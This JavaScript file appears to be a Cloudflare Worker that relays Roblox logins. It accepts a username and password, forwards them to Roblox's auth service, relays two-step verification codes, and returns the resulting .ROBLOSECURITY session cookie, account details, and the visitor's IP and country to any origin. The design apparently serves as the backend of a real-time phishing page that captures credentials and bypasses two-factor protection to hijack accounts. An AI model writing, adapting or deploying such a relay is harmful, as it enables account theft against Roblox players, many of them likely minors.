const AUTH = "https://auth.roblox.com";
const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Headers": "*",
  "Access-Control-Allow-Methods": "GET,POST,OPTIONS",
  "Access-Control-Expose-Headers": "*"
};
const json = (o, s = 200) =>
  new Response(JSON.stringify(o), { status: s, headers: { ...CORS, "content-type": "application/json" } });

function jar(res) {
  const all = res.headers.getSetCookie
    ? res.headers.getSetCookie()
    : [res.headers.get("set-cookie")].filter(Boolean);
  return all.map((c) => c.split(";")[0]);
}

function pickCookies(pairs) {
  const out = { str: "", robo: "" };
  for (const p of pairs) {
    if (p.startsWith(".ROBLOSECURITY=")) out.robo = p.slice(15);
    out.str += (out.str ? "; " : "") + p;
  }
  return out;
}

export default {
  async fetch(req) {
    if (req.method === "OPTIONS") return new Response(null, { headers: CORS });

    const url = new URL(req.url);
    const ua = req.headers.get("user-agent") ||
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";

    const base = {
      "content-type": "application/json",
      "accept": "application/json",
      "user-agent": ua,
      "origin": "https://www.roblox.com",
      "referer": "https://www.roblox.com/"
    };

    /* ---------- login ---------- */
    if (url.pathname === "/login" && req.method === "POST") {
      let username = "", password = "";
      try { ({ username, password } = await req.json()); } catch { return json({ status: 0 }); }

      const pre = await fetch(`${AUTH}/v2/login`, { method: "POST", headers: base, body: "{}" });
      const csrf = pre.headers.get("x-csrf-token");
      if (!csrf) return json({ status: 0, body: "no_csrf" });

      const res = await fetch(`${AUTH}/v2/login`, {
        method: "POST",
        headers: { ...base, "x-csrf-token": csrf },
        body: JSON.stringify({ ctype: "Username", cvalue: username, password })
      });

      const cookies = pickCookies(jar(res));
      const body = await res.text();

      let challengeId = "", method = "", target = "";
      try {
        const j = JSON.parse(body);
        const c = j.challenge;
        if (c) {
          challengeId = c.challengeId || "";
          method = (c.challengeType || "").toLowerCase();
          const md = c.challengeMetadata || c.metadata || {};
          target = md.twoStepVerificationMethod || md.method || "";
        }
      } catch {}

      return json({
        status: res.status,
        csrf,
        challengeId,
        method: method === "twostepverification" ? "code" : method,
        target,
        cookies: cookies.str,
        cookie: cookies.robo,
        ip: req.headers.get("cf-connecting-ip") || "",
        country: req.headers.get("cf-ipcountry") || ""
      });
    }

    /* ---------- verify ---------- */
    if (url.pathname === "/verify" && req.method === "POST") {
      let b = {};
      try { b = await req.json(); } catch { return json({ ok: false, status: 0 }); }

      const payload = JSON.stringify({
        actionType: "Login",
        challengeId: b.challengeId,
        code: b.code
      });

      const paths = ["/v2/twostepverification/verify", "/v2/login/verify"];
      let res = null;

      for (const p of paths) {
        res = await fetch(AUTH + p, {
          method: "POST",
          headers: { ...base, "x-csrf-token": b.csrf || "", "cookie": b.cookies || "" },
          body: payload
        });
        if (res.status !== 404) break;
      }

      const cookies = pickCookies(jar(res));
      await res.text();

      if (!res.ok && res.status !== 200) {
        return json({ ok: false, status: res.status, cookie: "" });
      }

      const robo = cookies.robo || "";
      let info = null;

      if (robo) {
        try {
          const u = await fetch("https://www.roblox.com/mobileapi/userinfo", {
            headers: { "cookie": `.ROBLOSECURITY=${robo}`, "user-agent": ua, "accept": "application/json" }
          });
          if (u.ok) info = await u.json();
        } catch {}
      }

      return json({ ok: true, status: res.status, cookie: robo, info });
    }

    return json({ ok: true, service: "rbx" });
  }
};
